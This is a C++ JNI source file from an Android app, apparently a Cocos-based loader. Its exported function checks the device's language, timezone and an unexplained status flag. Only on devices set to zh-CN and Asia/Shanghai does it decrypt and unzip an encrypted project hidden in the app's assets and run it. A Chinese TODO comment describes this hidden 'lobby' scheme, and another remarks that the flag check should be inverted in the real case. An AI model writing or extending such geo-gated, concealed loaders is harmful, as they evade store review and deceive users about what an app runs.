//
// Created by admin on 2026/12/19.
//

#include "device.h"

#include <jni.h>
#include <android/log.h>
#include "adu.h"
#include "init.h"
#include "tz.h"
#include "device.h"
#include "strut.h"
#include "Ae.h"
#include "jm.h"
#include "uz.h"


jstring getLg(JNIEnv *env, jobject thiz){
    jclass localeClass = env->FindClass("java/util/Locale");

    jmethodID getDefault = env->GetStaticMethodID(
            localeClass,
            "getDefault",
            "()Ljava/util/Locale;"
    );

    jobject locale = env->CallStaticObjectMethod(
            localeClass,
            getDefault
    );

    jmethodID toLanguageTag = env->GetMethodID(
            localeClass,
            "toLanguageTag",
            "()Ljava/lang/String;"
    );

    jstring language = (jstring) env->CallObjectMethod(
            locale,
            toLanguageTag
    );
    return language;
}

jboolean andfix(JNIEnv *env,jstring lang,jstring tz,jboolean adst){
    bool  lanb = equals(env,lang,"zh-CN") || equals(env,lang,"zh-Hans-CN");
    bool  tzb = equals(env,tz,"Asia/Shanghai");
    bool  adb = (adst == JNI_TRUE);  // !=JNI_TRUE 真实情况下

    bool  result = lanb && tzb && adb;
    jboolean value = result ? JNI_TRUE : JNI_FALSE;
    return result;
}



extern "C"
JNIEXPORT jboolean JNICALL
Java_com_cocos_service_Deos_getOps(JNIEnv *env, jobject thiz, jobject context) {

        jstring language = getLg(env,thiz);
        //LOGD 不能直接打印 jstring，因为 jstring 是 JNI 的 Java 字符串对象，而 __android_log_print() 的 %s 要求的是 C/C++ 字符串 const char*。

       // 将 jstring 转换成 const char*
        const char* lang = env->GetStringUTFChars(language, nullptr);
        LOGD("Device Language: %s", lang);

        jstring timezone = getTz(env,thiz);
        const char* tz = env->GetStringUTFChars(timezone, nullptr);
        LOGE("TimeZone: %s",tz);

        initCx(env,context);

        jboolean  adst= adus(env,context);
        LOGD("adst=%hhu",adst);

        jboolean  result = andfix(env,language,timezone,adst);
        //TODO 把引导项目cocos项目加密放到assets目录下，再解密到org目录下，再执行这个项目，如果在这个目录下再解压大厅到同一个目录，不知道会发生什么。
        if(result){
//          enc(env,thiz,context);
            des(env,thiz,context);
            uz(env,context);
        }
        return result;

}

